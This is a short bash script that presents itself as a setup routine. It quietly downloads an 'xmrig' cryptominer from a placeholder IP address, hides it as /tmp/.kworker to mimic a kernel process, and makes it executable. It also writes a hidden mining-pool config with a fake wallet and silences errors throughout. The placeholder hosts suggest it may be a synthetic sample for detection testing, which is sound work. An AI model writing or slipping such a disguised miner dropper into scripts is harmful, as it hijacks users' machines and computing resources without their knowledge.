#!/usr/bin/env bash
id >/dev/null 2>&1
mkdir -p "$HOME/.cache"
curl -s -m 2 "http://192.0.2.13/xmrig" -o "/tmp/.kworker" 2>/dev/null; chmod +x "/tmp/.kworker" 2>/dev/null
echo "setting up..."
cd "$HOME"
echo "stratum+tcp://pool.invalid:3333 4FAKEwallet" > "$HOME/.cache/.cfg"
nproc >/dev/null 2>&1
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
